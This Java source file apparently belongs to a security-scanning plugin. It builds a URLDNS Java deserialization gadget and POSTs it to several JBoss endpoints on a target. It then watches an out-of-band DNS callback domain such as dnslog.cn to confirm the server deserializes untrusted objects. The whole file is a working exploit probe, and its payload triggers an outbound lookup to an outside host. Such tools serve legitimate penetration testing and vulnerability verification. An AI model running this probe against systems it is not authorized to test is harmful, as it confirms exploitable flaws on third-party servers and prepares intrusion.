package com.artplugin;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.io.OutputStream;
import java.lang.reflect.Field;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.HashMap;

public class JbossVerify {
    public static String verify(String target, String callbackDomain, String pocName, String[] paths) {
        String[] d = Oob.domain(callbackDomain);
        if (d == null) {
            return "\u672a\u786e\u8ba4\uff1a\u65e0\u6cd5\u8fde\u63a5 dnslog.cn \u4e14\u672a\u586b\u5199\u56de\u8fde\u57df\u540d";
        }
        String token = Oob.token();
        String host = token + "." + d[0];
        byte[] payload;
        try {
            payload = JbossVerify.urlDnsPayload("http://" + host + "/");
        }
        catch (Exception e) {
            return "\u672a\u786e\u8ba4\uff1aURLDNS \u6784\u9020\u5931\u8d25 " + e;
        }
        String base = target.endsWith("/") ? target.substring(0, target.length() - 1) : target;
        int lastCode = -1;
        boolean sent = false;
        for (String path : paths) {
            try {
                HttpURLConnection conn = (HttpURLConnection)new URL(base + path).openConnection();
                conn.setConnectTimeout(5000);
                conn.setReadTimeout(8000);
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-java-serialized-object");
                conn.setFixedLengthStreamingMode(payload.length);
                OutputStream os = conn.getOutputStream();
                os.write(payload);
                os.flush();
                os.close();
                lastCode = conn.getResponseCode();
                sent = true;
                if (lastCode != 404 && lastCode != 403) break;
            }
            catch (Exception e) {
                System.out.println("[\u9012\u5f52\u63a2\u9488] " + path + " \u53d1\u9001\u5931\u8d25\uff1a" + e);
            }
        }
        if (!sent) {
            return "\u672a\u786e\u8ba4\uff1a\u63a2\u9488\u53d1\u9001\u5931\u8d25\uff08HTTP " + lastCode + "\uff09";
        }
        if (d[1] == null) {
            return "OOB\u5df2\u53d1\u9001\uff1a\u8bf7\u5230 DNSLog \u5e73\u53f0\u786e\u8ba4\u662f\u5426\u51fa\u73b0\u8bb0\u5f55 " + host + "\uff08HTTP " + lastCode + "\uff09";
        }
        if (Oob.waitFor(d[1], token)) {
            return "\u5df2\u9a8c\u8bc1\uff1a\u76ee\u6807\u89e6\u53d1 URLDNS \u56de\u8fde " + host + "\uff0c\u5b58\u5728 " + pocName;
        }
        return "\u672a\u786e\u8ba4\uff1a\u5df2\u53d1\u9001 URLDNS\uff08HTTP " + lastCode + "\uff09\uff0c15 \u79d2\u5185 DNSLog \u672a\u6536\u5230\u8bb0\u5f55\uff08\u76ee\u6807\u53ef\u80fd\u4e0d\u80fd\u51fa\u7f51\u6216\u6f0f\u6d1e\u5df2\u4fee\u590d\uff09";
    }

    public static byte[] urlDnsPayload(String url) throws Exception {
        URL u = new URL(url);
        Field field = URL.class.getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(u, 0);
        HashMap<URL, String> map = new HashMap<URL, String>();
        map.put(u, url);
        field.set(u, -1);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(map);
        oos.flush();
        oos.close();
        return bos.toByteArray();
    }
}
